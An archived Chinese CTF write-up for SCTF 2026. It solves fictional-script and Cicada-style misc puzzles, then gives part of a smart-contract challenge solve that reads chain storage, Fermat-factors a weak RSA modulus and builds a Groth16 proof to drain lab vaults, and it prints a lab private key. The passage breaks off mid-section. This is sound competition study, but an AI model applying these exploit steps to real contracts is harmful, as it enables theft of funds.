---
title: SCTF 2026
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/SCTF2026
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: Aristore 的个人博客，记录 CTF、渗透测试、数字取证、应急响应与独立开发中的学习、实践和思考。
license: 版权归原作者所有
content_hash: sha256:42aed1e15848354ca096508109edf7e79a9c6f334f2ec462e3eec28de7eafecb
---

> **原文标题**：SCTF 2026
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/SCTF2026>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 唉，很不巧比赛当天撞上了期末考，幸运的是晚上考完回来比赛还没结束，赶上了比赛的下半场。
> 以下 WriteUp 中的合约题和密码题均由 `Codex(gpt-5.4 xhigh)` 独立完成，但是其余题目为人工完成。
> 先放人类解出来的题吧。

# Misc

## Let’s dance together!

### Challenge

> Jumping Grooving Dancing Everybody
> Rooling Moving Singing Night&Day
> Let’s Fun Fun Together
>
> 来来让我们蹦蹦跳跳
> 天天唱歌跳舞乐逍遥
> 让我们一起来玩耍

### Solution

> Solved with `@tiran` and `@ThTsOd`

#### 1: `M00N`

谷歌识图发现是 **Zodiac Killer Cipher**

![SCTF2026-1](./images/01.webp)

下图出自：<https://tr.pinterest.com/pin/509891989056278424/>

![SCTF2026-2](./images/02.webp)

解了两行就润去考试了，后半部分翻译工作由 `@ThTsOd` 师傅完成

A CAPITAL LETTER WITH TWO TALL PEAKS AND A VALLEY BETWEEN THEM: `M`

A DIGIT SHAPED LIKE A HOLLOW FULL MOON: `0`

THE SAME AS THE SECOND: `0`

A CAPITAL LETTER BUILT FROM TWO TALL WALLS AND A SLANTING BRIDGE: `N`

#### 2: `L1T@`

《原神》中的 **稻妻文**

![SCTF2026-3](./images/03.webp)

SHAPE LIKE A STANDING RIGHT ANGLE: `L`

A NUMBER LIKE A LONELY STRAIGHT LINE: `1`

SHAPE LIKE A TALL COLUMN WITH A FLAT TOP: `T`

A SPECIAL CHARACTER LOWERCASE A SURROUNDED BY A CIRCLE: `@`

#### 3: `9X1E`

**小篆**，使用 OCR 识别：<https://www.zitiewang.com/zhuanshu/> | <https://api.shufashibie.com/page/index.html>

带尾巴的圆形的数字: `9`

像横箸的沙漏形狀: `X`

像小棍子的数字: `1`

两个叠起来的缺少右侧的盒子: `E`

#### 4: `3VH0`

*この素晴らしい世界に祝福を！* 中的 **KonosubaCube**，[異世界文字編輯器](https://hbl917070.github.io/Konosuba-text/index.html)

我在去考试前找到了图片右下角的剪影出处是 *この素晴らしい世界に祝福を！*

![SCTF2026-31](./images/04.webp)

然后后续由 `@tiran` 师傅解出

![SCTF2026-4](./images/05.webp)

![SCTF2026-32](./images/06.webp)

以下为赛后我在不知道是 KonosubaCube 前提下的分析🤡（应该可以作为破译基于英文字母的未知虚构文字的一种参考思路）：

首先确认出字母  `a` 是没有任何争议的

![SCTF2026-5](./images/07.webp)

然后从含有字母 `a` 且字母数量最少的单词入手，在这里就体现在第一行的 “A `a` BC” （此处使用大写字母表示未知字符，同一个单词中的相同的大写字母代表它们是相同的字符，下同） 和第二、四行一模一样的 “AB `a` A” 这两个只有4个字母的单词，显然第二行的那个单词由于有一个重复的字母会比较好找，就从它入手

我的解题方法是直接查词典 [《牛津英汉词典》](https://github.com/yyt6801/Dict)，通过约束条件查出符合要求的单词，然后从中找出看上去可能性最大的单词（当然我觉得本题也可以将每个虚构文字映射到一个字母中，然后按照古典密码的方式去解，借助 [quipqiup](https://www.quipqiup.com/) 分析字频应该也能解出来；但是由于可以直接用自然语言将规则告诉大模型，让大模型直接编写匹配规则来查找，因此我就懒得去做虚构文字和字母的一一映射了，直接匹配之后加入一些合理猜测就能解出来个七七八八）

搜索的脚本框架如下：

python

```python
1from pathlib import Path
2
3# 匹配规则
4def is_match(line: str) -> bool:
5    pass
6
7def main() -> None:
8    dict_dir = Path(__file__).resolve().parent / "DICT"
9    seen = set()
10    for subdir in sorted(path for path in dict_dir.iterdir() if path.is_dir()):
11        for txt_file in sorted(path for path in subdir.iterdir() if path.is_file() and path.suffix.lower() == ".txt"):
12            with txt_file.open("r", encoding="utf-8", errors="ignore") as file:
13                for line in file:
14                    if is_match(line):
15                        word = line.strip()
16                        key = word.lower()
17                        if key not in seen:
18                            seen.add(key)
19                            print(word)
20
21if __name__ == "__main__":
22    main()
```

根据 “AB `a` A” 的约束得到匹配函数：

python

```python
1def is_match(line: str) -> bool:
2    raw_line = line.rstrip("\r\n")
3    word = raw_line.strip()
4    if raw_line != word or not word:
5        return False
6    if len(word) != 4:
7        return False
8    if not word.isalpha():
9        return False
10    word_lower = word.lower()
11    if word_lower[2] != "a":
12        return False
13    if word_lower[0] != word_lower[3]:
14        return False
15    if word_lower[1] in {word_lower[0], word_lower[2], word_lower[3]}:
16        return False
17    return True
```

输出为：

python

```python
1blab
2dead
3rear
4roar
5teat
6that
7twat
```

这里面出现了一个非常常见的词 `that`，暂时就认为这个单词是 `that`（并不是其他单词不常见，而是 `that` 远比其他词常见）

基于这个推测我们知道了字母 `t` 和 `h` 代表的虚构文字，然后已知信息就变成了这样：

![SCTF2026-6](./images/08.webp)

下一步可以找第一行的 “AB `t` `h`” 和 “A `a` B `t`”

先找 “AB `t` `h`”：

python

```python
1def is_match(line: str) -> bool:
2    raw_line = line.rstrip("\r\n")
3    word = raw_line.strip()
4    if raw_line != word or not word:
5        return False
6    if len(word) != 4:
7        return False
8    if not word.isalpha():
9        return False
10    word_lower = word.lower()
11    if word_lower[2] != "t":
12        return False
13    if word_lower[3] != "h":
14        return False
15    if word_lower[0] == word_lower[1]:
16        return False
17    return True
```

输出：

text

```
1bath
2both
3Cath
4kith
5lath
6loth
7moth
8myth
9oath
10path
11pith
12with
```

接着找 “A `a` B `t`”：

python

```python
1def is_match(line: str) -> bool:
2    raw_line = line.rstrip("\r\n")
3    word = raw_line.strip()
4    if raw_line != word or not word:
5        return False
6    if len(word) != 4:
7        return False
8    if not word.isalpha():
9        return False
10    word_lower = word.lower()
11    if word_lower[1] != "a":
12        return False
13    if word_lower[3] != "t":
14        return False
15    if word_lower[0] == word_lower[2]:
16        return False
17    return True
```

输出：

text

```
1bait
2Bart
3bast
4cant
5Capt
6cart
7cast
8daft
9dart
10east
11fact
12fart
13fast
14gait
15GATT
16haft
17halt
18hart
19kart
20last
21malt
22mart
23mast
24oast
25pact
26pant
27part
28past
29raft
30rant
31rapt
32salt
33tact
34tart
35taut
36vast
37waft
38wait
39want
40wart
41watt
```

“A `a` B `t`” 的筛选结果太多了，我们先看 “AB `t` `h`”

“AB `t` `h`” 后面跟着的是不定冠词 `a`，这就意味着 “AB `t` `h`” 只可能是及物动词/介词/形容词/限定词/数词等，在输出结果中符合语法要求的就只有 `with/loth`，而 `with` 远比 `loth` 常见，这里极大概率就是 `with` 了，基于此继续推进：

![SCTF2026-7](./images/09.webp)

然后字母 `o` 也跟着出来了（理由是第一行末尾和第二行开头的 `two`，这里只可能是 `two`），继续推进：

![SCTF2026-8](./images/10.webp)

看第一行的 “`i` A”：

python

```python
1def is_match(line: str) -> bool:
2    raw_line = line.rstrip("\r\n")
3    word = raw_line.strip()
4    if raw_line != word or not word:
5        return False
6    if len(word) != 2:
7        return False
8    if not word.isalpha():
9        return False
10    return word.lower()[0] == "i"
```

输出：

text

```
1id
2ie
3if
4in
5IQ
6is
7it
```

`two` 前面的词通常是介词/动词/少数名词/缩写/某些固定搭配中的代词或副词，因此这里有可能是 `in/is/it`，然而这里的 `two` 极大概率是数词，所以就只可能是 `in` 了，基于此继续推进：

![SCTF2026-9](./images/11.webp)

第二行的 `not` 也能侧面印证目前做的应该都是对的，接下来找这个 `not` 前面的 “A `o`”：

python

```python
1def is_match(line: str) -> bool:
2    raw_line = line.rstrip("\r\n")
3    word = raw_line.strip()
4    if raw_line != word or not word:
5        return False
6    if len(word) != 2:
7        return False
8    if not word.isalpha():
9        return False
10    return word.lower()[1] == "o"
```

输出：

text

```
1CO
2do
3FO
4go
5ho
6KO
7lo
8mo
9no
10PO
11so
12to
13WO
```

`not` 前面通常会是助动词/情态动词/be 动词/不定式 to/某些固定搭配，所以这里可能的是 `do/so/to/go`，然而又由于它在 `that` 后，因此就只可能是 `do/go`，其中 `go` 只能算勉强符合要求，最佳选项只能是 `do`，基于此继续推进：

![SCTF2026-10](./images/12.webp)

下一步看第四行的 “A `o`：

python

```python
1def is_match(line: str) -> bool:
2    raw_line = line.rstrip("\r\n")
3    word = raw_line.strip()
4    if raw_line != word or not word:
5        return False
6    if len(word) != 5:
7        return False
8    if not word.isalpha():
9        return False
10    word_lower = word.lower()
11    if word_lower[1] != "o":
12        return False
13    if word_lower[3] != "n" or word_lower[4] != "d":
14        return False
15    return True
```

输出：

text

```
1ob
2of
3oh
4OM
5on
6op
7or
8OS
9OT
10OU
11ox
12oz
```

能放在不定冠词 `a` 前面的是介词/及物动词/少数副词、连词等，因此候选词有 `of/on/or` ，由于不可能是 `on`（因为前面解出过 `n`，`n` 不长这样），所以就只能是 `of/or`，这里暂时猜不出来就先搁置，反正这个字母在图中就只出现了这一次

目前已经解出的字母有 `adhinotw`，下一步找第二行的 “`i` `n` `t` ABCADE”：

python

```python
1def is_match(line: str) -> bool:
2    raw_line = line.rstrip("\r\n")
3    word = raw_line.strip()
4    if raw_line != word or not word:
5        return False
6    if len(word) != 9:
7        return False
8    if not word.isalpha():
9        return False
10    word_lower = word.lower()
11    if word_lower[0] != "i" or word_lower[1] != "n" or word_lower[2] != "t":
12        return False
13    if word_lower[8] != "t":
14        return False
15    wildcard_letters = word_lower[3:8]
16    if word_lower[3] != word_lower[6]:
17        return False
18    if len({word_lower[3], word_lower[4], word_lower[5], word_lower[7]}) != 4:
19        return False
20    if any(ch in set("adhinotw") for ch in wildcard_letters):
21        return False
22    return True
```

输出：

text

```
1intercept
2interject
3intersect
```

这三个单词都符合语法要求，那就只能从词义层面上猜了

`intercept` 是拦截，`interject` 是插话，`intersect` 是交叉，从语义自然度来看最自然最可能的是 `intersect`，基于此继续推进：

![SCTF2026-11](./images/13.webp)

目前已经解出的字母有 `acdehinorstw`，下一步找第一行的 “A `i` `s` `s` `i` `n` B”：

python

```python
1def is_match(line: str) -> bool:
2    raw_line = line.rstrip("\r\n")
3    word = raw_line.strip()
4    if raw_line != word or not word:
5        return False
6    if len(word) != 7:
7        return False
8    if not word.isalpha():
9        return False
10    word_lower = word.lower()
11    if word_lower[1:6] != "issin":
12        return False
13    forbidden = set("acdehinorstw")
14    if word_lower[0] in forbidden or word_lower[6] in forbidden:
15        return False
16    return True
```

输出是空的，说明这个词很可能不是原型，因此不难推测末尾应当是 `ing`，所以转而寻找 “A `i` `s` `s`”：

python

```python
1def is_match(line: str) -> bool:
2    raw_line = line.rstrip("\r\n")
3    word = raw_line.strip()
4    if raw_line != word or not word:
5        return False
6    if len(word) != 4:
7        return False
8    if not word.isalpha():
9        return False
10    word_lower = word.lower()
11    if word_lower[1:] != "iss":
12        return False
13    if word_lower[0] in set("acdehinorstw"):
14        return False
15    return True
```

输出：

text

```
1kiss
2miss
3piss
```

`kiss` 放在这里很奇怪，`piss` 太粗俗（显然不可能是这个），所以只可能是 `miss`，基于此继续推进：

![SCTF2026-12](./images/14.webp)

目前已经解出的字母有 `acdeghimnorstw`，下一步找第一行和最后一行的 “`s` `m` `a` AA”：

python

```python
1def is_match(line: str) -> bool:
2    raw_line = line.rstrip("\r\n")
3    word = raw_line.strip()
4    if raw_line != word or not word:
5        return False
6    if len(word) != 5:
7        return False
8    if not word.isalpha():
9        return False
10    word_lower = word.lower()
11    if word_lower[:3] != "sma":
12        return False
13    if word_lower[3] != word_lower[4]:
14        return False
15    if word_lower[3] in set("acdeghimnorstw"):
16        return False
17    return True
```

输出结果只有 `small`，基于此继续推进：

![SCTF2026-13](./images/15.webp)

都解到这个份上了，能一眼丁真 `numbers` `of` `look` `like` `round`，不用找，是根据上下文感觉出来的

![SCTF2026-14](./images/16.webp)

目前已经解出的字母有 `abcdeghiklmnorstuw`，下一步找第一行的 “A `a` `r` `t`”：

python

```python
1def is_match(line: str) -> bool:
2    raw_line = line.rstrip("\r\n")
3    word = raw_line.strip()
4    if raw_line != word or not word:
5        return False
6    if len(word) != 4:
7        return False
8    if not word.isalpha():
9        return False
10    word_lower = word.lower()
11    if word_lower[1:] != "art":
12        return False
13    if word_lower[0] in set("abcdeghiklmnorstuw"):
14        return False
15    return True
```

输出：

text

```
1fart
2part
```

`fart` 是放屁，只可能是 `part`

至此就全部解出来了

![SCTF2026-15](./images/17.webp)

NUMBERS WITH A SMALL PART MISSING IN TWO RINGS: `3`
TWO SLASHES THAT DO NOT INTERSECT: `V`
A SEGMENT OF A LADDER: `H`
NUMBERS THAT LOOK LIKE SMALL ROUND HOLES: `0`

#### 5: `KQ6z`

*Star Wars* 中的 **Aurebesh**，使用 OCR 识别：<https://aurebesh.dbstory.jp/en/>

![SCTF2026-16](./images/18.webp)

TWO DIAGONAL LINES MEETING AT A POINT: `K`
A CIRCLE WITH ONE VERTICAL SIDE: `Q`
A CIRCLE POKES OUT ITS HEAD NUMBER: `6`
LOWERCASE LETTER PARALLEL LINES ARE CONNECTED BY A LINE: `z`
UNLESS SPECIFI CALLY MENTIONED THE DEFAULT IS UPPERCASE LETTERS

拼接得到压缩包 `dancing_rabbit.zip` 的解压密码 `M00NL1T@9X1E3VH0KQ6z`，解压缩得到 `dancing_rabbit.mp4`

#### Dancing Rabbit

后续部分赛中由 `@ThTsOd` 师傅完成，以下为我根据 `@ThTsOd` 师傅的解题思路进行的复现

首先提取视频的每一帧：

bash

```bash
1ffmpeg -i dancing_rabbit.mp4  out1/frame_%04d.png
```

发现存在很多重复帧

然后通过计算感知哈希及其汉明距离来去重：

bash

```bash
1import cv2
2from pathlib import Path
3
4input_dir = "out1"
5output_dir = "out2"
6threshold = 0.1
7
8def image_hash(img):
9    """计算感知哈希"""
10    img = cv2.resize(img, (8, 8))
11    gray = cv2.cvtColor(img, cv2.COLOR_BGR2GRAY)
12    avg = gray.mean()
13    hash_val = 0
14    for i in range(8):
15        for j in range(8):
16            if gray[i, j] > avg:
17                hash_val |= (1 << (i * 8 + j))
18    return hash_val
19
20def hamming_distance(h1, h2):
21    """计算汉明距离"""
22    return bin(h1 ^ h2).count('1')
23
24files = sorted(Path(input_dir).glob("*.png"), key=lambda x: int(x.stem.split('_')[-1]))
25
26last_hash = None
27keep_idx = 0
28
29for f in files:
30    img = cv2.imread(str(f))
31    if img is None:
32        continue
33    cur_hash = image_hash(img)
34
35    # 第一张或与上一张保留的差异大于阈值时保留
36    if last_hash is None or hamming_distance(last_hash, cur_hash) > threshold:
37        keep_idx += 1
38        cv2.imwrite(f"{output_dir}/{keep_idx:04d}.png", img)
39        last_hash = cur_hash
```

![SCTF2026-17](./images/19.webp)

推测是*The Adventure of the Dancing Men* 中的 **Dancing Men Cipher**，对照着下图进行解密（图片出自：[Dancing Men Cipher | Boxentriq](https://www.boxentriq.com/alphabets/dancing-men-cipher)）

![SCTF2026-18](./images/20.webp)

获取到 `KEYIS3YC1WVERSYC`，根据语义猜测这里拿到的 key 应当是 `3YC1OVERSYC`

这个 key 用于解开拼接在视频文件末尾的加密压缩包

解开压缩包即可得到 flag

### FLAG

flag

```
🚩SCTF{You_can_solve_this? Really? I_dont_believe}
```

## SYC4113

### Challenge

> 深陷兔子洞中……
> 那个夏天蝉声四起
> 你知道这一切不过都是幻梦一场，
> 但愿永远永远不要醒来。
> Trapped deep in the rabbit hole…
> That summer, the cicadas sang everywhere.
> You know it’s all just a dream,
> I wish I would never, ever wake up.

### Solution

> Solved with `@tiran`

本题是对 `Cicada 3301` 的模仿

![SCTF2026-19](./images/21.webp)

首先在文件尾拿到密文

text

```
1JLHZHYZH`ZAo{{wzA66ptn5jku85}pw6p6=h9hj:>>=@==8f8>?88?>;;>5qwn
```

![SCTF2026-20](./images/22.webp)

[ROT47 Brute Force - CyberChef](https://gchq.github.io/CyberChef/#recipe=ROT47_Brute_Force(100,0,true,'')&input=SkxIWkhZWkhgWkFve3t3ekE2NnB0bjVqa3U4NX1wdzZwNj1oOWhqOj4%2BPUA9PThmOD4/ODg/Pjs7PjVxd24)

爆破 ROT47 得到 `CEASARSAYS:https://img.cdn1.vip/i/6a2ac37769661_1781187447.jpg`

得到图片：

![SCTF2026-21](./images/23.webp)

参考 `Cicada 3301` 的思路不难想到这里是 OutGutss 隐写

![SCTF2026-22](./images/24.webp)

得到：

text

```
1URL:https://www.iplant.cn/foc/pdf/Fabaceae.pdf
2VHJpZm9saXVtIHJlcGVucw==550
32:4:2:1
42:7:8:4
52:9:7:2
62:10:6:1
73:1:2:7
83:2:1:6
94:1:1:9
104:2:6:1
114:4:8:3
125:1:4:9
136:1:1:5
147:1:1:4
157:7:2:1
167:9:1:6
179:1:3:6
189:1:4:2
199:3:5:1
209:3:10:2
219:5:2:8
229:11:2:4
2311:1:6:6
2411:2:5:6
2511:3:1:4
2611:4:4:2
2711:5:4:6
2812:1:1:9
2912:1:4:3
```

先下载 PDF 文档 <https://www.iplant.cn/foc/pdf/Fabaceae.pdf>

`VHJpZm9saXVtIHJlcGVucw==` 解码得到 `Trifolium repens`，翻到页码 550 就能看到

![SCTF2026-23](./images/25.webp)

取字规则由 `@tiran` 师傅提供

![SCTF2026-24](./images/26.webp)

取字规则应是：

text

```
1第一位:行号:单词号:字符号
```

其中第一位的编号方式是：

text

```
1限定在 PDF 第 550 页
2去掉页眉、页码、物种标题、中文名
3只数英文正文/分布段落
4跨栏续写的同一段要合并
5页面最上方上一物种残留内容算第 1 块
```

所以编号大概是：

text

```
1上一物种残留正文/分布
2Trifolium repens 描述段
3Trifolium repens 分布段
4Trifolium hybridum 描述段
5Trifolium hybridum 分布段
6Trifolium aureum 异名段
7Trifolium aureum 描述段，跨左右栏合并
8Trifolium aureum 分布段
9Trifolium campestre 描述段
10Trifolium campestre 分布段
11Trifolium dubium 描述段
12Trifolium dubium 分布段
```

按这个规则，前三个数字照常取：**第几行、第几个单词、第几个字符**。

验证前几组：

text

```
12:4:2:1 -> w
22:7:8:4 -> w
32:9:7:2 -> b
42:10:6:1 -> r
53:1:2:7 -> d
```

继续完整取完得到：

text

```
1wwbrd.lanzoum.com/sycsecret
```

![SCTF2026-25](./images/27.webp)

下载这个压缩包，里面有两段音频

`morse.mp3` 识别结果如图：

![SCTF2026-26](./images/28.webp)

`CONTACT US USING SYC FOLLOWED BY THE PRODUCT OF THREE PRIME NUMBERS AND A 163 EMAIL ADDRESS.`

`hint.wav` 使用 [Whisper](https://huggingface.co/spaces/openai/whisper) 识别文字如图：

![SCTF2026-27](./images/29.webp)

`Well done! Now you need to find three prime numbers, one of which is 523. Good luck!`

![SCTF2026-28](./images/30.webp)

经过 `@tiran` 师傅提醒，参考 `Cicada 3301` 的思路可以知道另外两个质数是最开始那张图片的尺寸 `631 × 661`

![SCTF2026-29](./images/31.webp)

相乘得到 `218138593`

因此给邮箱 `SYC218138593@163.com` 发送邮件

![SCTF2026-30](./images/32.webp)

### FLAG

flag

```
🚩SCTF{A_voice_from_a_high_place_naturally_carries_far-it_is_not_relying_on_the_autumn_wind}
```

## The Last Honest Witness

### Challenge

> *~~事_故发生@后的{第七.天，**委员会$公开**了一^份很薄]的档\案:D~~*
>
> 委员会Kevin说，~~可信~~的是?~~nc 1.95.63.227 5000~~

### Solution

附件里最关键的是这几个文件：

- `Challenge.sol`
- `Groth16Verifier.sol`
- `zk/LastHonestWitness.circom`
- `README.md`

直接读 `Challenge.sol`，先把真正的过关条件捋出来。`claim(...)` 一共做了四件事：

1. 检查 `publicSignals[0/1/2/4]` 是否等于链上保存的 `modulus / merkleRoot / RECIPIENT_COMMITMENT / EXTERNAL_NULLIFIER`
2. 调 `Groth16Verifier.verifyProof(...)` 验证 Groth16 proof
3. 额外校验 `pageA / pageB / pageC`
4. 三个 vault 全部 `sweep`

所以这个题本质上不是“找一个洞跳过验证”，而是把验证材料真的凑齐。

然后看电路 `zk/LastHonestWitness.circom`。这里能提炼出三条最重要的信息：

- witness 里需要 `p, q, plaintext, pathElements, pathIndices`
- 电路强制 `p * q == modulus`
- `recipientCommitment = Poseidon([1, plaintext])`
- `identitySecret = Poseidon([2, plaintext, p, q, externalNullifier])`
- `nullifierHash = Poseidon([5, identitySecret, externalNullifier])`
- 叶子是 `Poseidon([3, identitySecret, recipientCommitment])`
- Merkle 内部节点是 `Poseidon([4, left, right])`

继续看 `README.md`：

- `Setup` 的 `slot 0..3` 分别是 `challenge / N / e / c`
- `WitnessRoot(bytes32 indexed merkleRoot)` 事件里有根
- `externalNullifier = 48879`
- `recipientCommitment` 已知
- Page A/B/C 其实就是三道附加题

这一步基本已经定方向了：先从链上把真实参数抠出来，再分别解主 witness、Page A、Page B、Page C。

#### 先起实例

平台菜单里先选 `2`，挑战 ID 默认就是 `06_last_honest_witness`，然后输入 Team Token。

当时拿到的是：

text

```
1RPC URL        : http://1.95.63.227:5006
2Setup contract : 0x5FbDB2315678afecb367f032d93F642f64180aa3
3Player address : 0x70997970C51812dc3A010C7d01b50e0d17dc79C8
4Player key     : 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d
```

复现时这几个值会变，后面命令里的 `RPC / SETUP / PK` 要用实际的实例替换。

#### 先从链上取真实参数

先取 `challenge` 地址：

bash

```bash
1cast call "$SETUP" "challenge()(address)" --rpc-url "$RPC"
```

然后按题目提示直接读 `Setup` 的 storage：

bash

```bash
1cast storage "$SETUP" 0 --rpc-url "$RPC"
2cast storage "$SETUP" 1 --rpc-url "$RPC"
3cast storage "$SETUP" 2 --rpc-url "$RPC"
4cast storage "$SETUP" 3 --rpc-url "$RPC"
```

我拿到的是：

text

```
1slot 0 = 0x000000000000000000000000b7a5bd0345ef1cc5e66bf61bdec17d2461fbd968
2slot 1 = 0x000000000000000000000000000000000076870a0dfd2fa954279797d51d6465
3slot 2 = 0x0000000000000000000000000000000000000000000000000000000000010001
4slot 3 = 0x000000000000000000000000000000000048293d55636f66e966dcca4be7339c
```

也就是：

text

```
1challenge = 0xB7A5bd0345EF1Cc5E66bf61BdeC17D2461fBd968
2N = 615429951214616213145619887722161253
3e = 65537
4c = 374681811952606249888216577959474076
```

接着取部署时打出来的 root。这里直接查 `Setup` 的所有 logs 就行：

bash

```bash
1cast logs --rpc-url "$RPC" --from-block 0 --json
```

唯一一条日志长这样：

json

```json
1[
2  {
3    "address":"0x5FbDB2315678afecb367f032d93F642f64180aa3",
4    "topics":[
5      "0x7d9558755fbfd8756a0f8a071eacea342ff922791f8ba4577189c12f93d17a1b",
6      "0x11186d63282202899b6e66817c7fda3dd55fdd3d6b3d4feeaec62ba00ed70a94"
7    ]
8  }
9]
```

第二个 topic 就是 indexed 的 `merkleRoot`，所以：

text

```
1merkleRoot = 0x11186d63282202899b6e66817c7fda3dd55fdd3d6b3d4feeaec62ba00ed70a94
```

到这里主 proof 的公开输入已经知道四个了：

- `modulus`
- `merkleRoot`
- `recipientCommitment`（题目给）
- `externalNullifier = 48879`

剩下还差：

- `plaintext`
- `p, q`
- `nullifierHash`
- `Merkle path`

#### 主 witness：先分解实例 RSA

看到 `N` 之后第一反应就是位数太小了。直接算一下只有 119 bit，已经很不对劲了。

而且题目 Marginalia 里有一句 `The two guardians of the modulus were born almost at the same time.`，这句话基本就是在暗示两个因子很接近，直接上 Fermat。

附上脚本：

python

```python
1from math import isqrt
2
3N = 615429951214616213145619887722161253
4
5def fermat_factor(n):
6    a = isqrt(n)
7    if a * a < n:
8        a += 1
9    while True:
10        b2 = a * a - n
11        b = isqrt(b2)
12        if b * b == b2:
13            return a - b, a + b
14        a += 1
15
16p, q = fermat_factor(N)
17print(p)
18print(q)
```

输出是：

text

```
1784493436055779473
2784493436055795861
```

两个因子确实都小于电路要求的 `2^60`。

继续用私钥指数解密：

python

```python
1N = 615429951214616213145619887722161253
2e = 65537
3c = 374681811952606249888216577959474076
4p = 784493436055779473
5q = 784493436055795861
6
7phi = (p - 1) * (q - 1)
8d = pow(e, -1, phi)
9m = pow(c, d, N)
10
11print(m)
12print(hex(m))
13print(m.to_bytes((m.bit_length() + 7) // 8, "big"))
```

输出：

text

```
1474401937379412746004845
20x6475616c2d636c61696d
3b'dual-claim'
```

主明文就是 `dual-claim`。

#### 主 witness：自己复原 Poseidon commitment 和 Merkle path

这时已经知道：

- `p`
- `q`
- `plaintext = dual-claim`
- `externalNullifier = 48879`

接下来需要完全按电路的 Poseidon 逻辑把叶子和 Merkle path 算出来。

先安装 Node 依赖：

bash

```bash
1npm install
```

然后写一个 `build_input.js`：

javascript

```javascript
1const fs = require("fs");
2const circomlibjs = require("circomlibjs");
3
4const EXTERNAL_NULLIFIER = 48879n;
5const LEAF_COUNT = 32;
6
7function toDec(x) {
8  return x.toString(10);
9}
10
11async function main() {
12  const p = 784493436055779473n;
13  const q = 784493436055795861n;
14  const plaintext = 474401937379412746004845n;
15
16  const poseidon = await circomlibjs.buildPoseidon();
17  const F = poseidon.F;
18  const H = (arr) => BigInt(F.toString(poseidon(arr)));
19
20  const commitment = H([1n, plaintext]);
21  const identitySecret = H([2n, plaintext, p, q, EXTERNAL_NULLIFIER]);
22  const nullifierHash = H([5n, identitySecret, EXTERNAL_NULLIFIER]);
23  const activeLeaf = H([3n, identitySecret, commitment]);
24  const emptyLeaf = (i) => H([6n, BigInt(i), EXTERNAL_NULLIFIER]);
25  const node = (l, r) => H([4n, l, r]);
26
27  const activeIndex = Number((plaintext + p + q) % BigInt(LEAF_COUNT));
28
29  const leaves = Array.from({ length: LEAF_COUNT }, (_, i) => emptyLeaf(i));
30  leaves[activeIndex] = activeLeaf;
31
32  const pathElements = [];
33  const pathIndices = [];
34
35  let pos = activeIndex;
36  let level = leaves;
37  while (level.length > 1) {
38    const sib = pos ^ 1;
39    pathElements.push(level[sib]);
40    pathIndices.push(pos & 1);
41
42    const next = [];
43    for (let i = 0; i < level.length; i += 2) {
44      next.push(node(level[i], level[i + 1]));
45    }
46    level = next;
47    pos = Math.floor(pos / 2);
48  }
49
50  const input = {
51    p: toDec(p),
52    q: toDec(q),
53    plaintext: toDec(plaintext),
54    pathElements: pathElements.map(toDec),
55    pathIndices: pathIndices.map(String),
56    modulus: toDec(p * q),
57    merkleRoot: toDec(level[0]),
58    recipientCommitment: toDec(commitment),
59    nullifierHash: toDec(nullifierHash),
60    externalNullifier: toDec(EXTERNAL_NULLIFIER),
61  };
62
63  console.log("activeIndex =", activeIndex);
64  console.log("commitment =", input.recipientCommitment);
65  console.log("nullifierHash =", input.nullifierHash);
66  console.log("merkleRoot =", input.merkleRoot);
67  console.log("pathElements =", input.pathElements);
68  console.log("pathIndices =", input.pathIndices);
69
70  fs.writeFileSync("input.json", JSON.stringify(input, null, 2));
71}
72
73main().catch((err) => {
74  console.error(err);
75  process.exit(1);
76});
```

运行 `node build_input.js` 得到输出：

text

```
1activeIndex = 19
2commitment = 9377985761090098792458769157668700179213141594497154267610801610404565099971
3nullifierHash = 8001422557285569920145416452913385853486935919178479204688850774075157728239
4merkleRoot = 7732477719083212578752387109071435927399654988182031884976220637137317857940
5pathElements = [
6  "874675326382774462054630929016717981861462723595828740292177025972775927434",
7  "19943173586091128697334008428163649708845449978603366252200849417666253314432",
8  "16689636870606738318060891275272923924592354516689187994655446288729329006723",
9  "21083317342806533467828828775639565042262296421050300171881756044840448656563",
10  "17692553387200295000386717926929881080497211676075635199960301299611063362988"
11]
12pathIndices = [ "1", "1", "0", "0", "1" ]
```

这里最关键的是两点：

- `recipientCommitment` 正好等于题目给定常量
- `merkleRoot` 正好等于链上日志里的 root

这说明主 witness 已经全部对上了。

#### 生成 Groth16 proof

有了 `input.json` 后，直接用题目给的 wasm 和 zkey 生成 proof：

bash

```bash
1npx snarkjs groth16 fullprove input.json zk/LastHonestWitness.wasm zk/LastHonestWitness_final.zkey proof.json public.json
2npx snarkjs zkey export soliditycalldata public.json proof.json
```

我这边导出的 calldata 是：

text

```
1["0x225b331657d324c8103bd6e064faea551dff579d59d8d74d5e8822f3a74d9425", "0x25cf2b5be2bb11a1bad7175e6c11e32baba439234a397364e714ca9ccbde9fb2"],[["0x0e189938c1eec38a2c3bb4be1ba5f3e05f0acf883236a9e73cd2d054489e0f1b", "0x0d17b9880695d3cfa61f1ab5cc3f1e82999615acd0186f75d753ed3adefc8d09"],["0x1ae88249a37ab0084da9e152bec5ac20cda1b0e721621c91b0a5e305edad1da3", "0x0207c5264808fadffc1ee47c868916f4c32659d40154fd1e967b0ca934dccbb4"]],["0x2ff044c69c3363a9242e814afd6ddcfeec13b63c79f4b5d390d13ec172b97aa4", "0x296ba1f75f39921fe884737df6f71aa580b07f24cad712accb3c9612ba1b238c"],["0x000000000000000000000000000000000076870a0dfd2fa954279797d51d6465","0x11186d63282202899b6e66817c7fda3dd55fdd3d6b3d4feeaec62ba00ed70a94","0x14bbc078a933a929a55168a51767c518bf165252d3532a97791ba8ea438425c3","0x11b0a509a327decb662d61f27f31e07f64a8eb7ee5a7955010b9f04e19234bef","0x000000000000000000000000000000000000000000000000000000000000beef"]
```

第一次我把 `proof.json` 里的 `pi_b` 原样塞进 `claim`，结果链上直接 `InvalidProof`。后来回头看，真正该用的是 `soliditycalldata` 导出的那组顺序，也就是上面这份。

#### Page A：related-message RSA 直接联立

再看 `Challenge.sol` 里的 Page A：

solidity

```solidity
1function _verifyPageA(uint256 plaintext_) internal pure {
2    if (
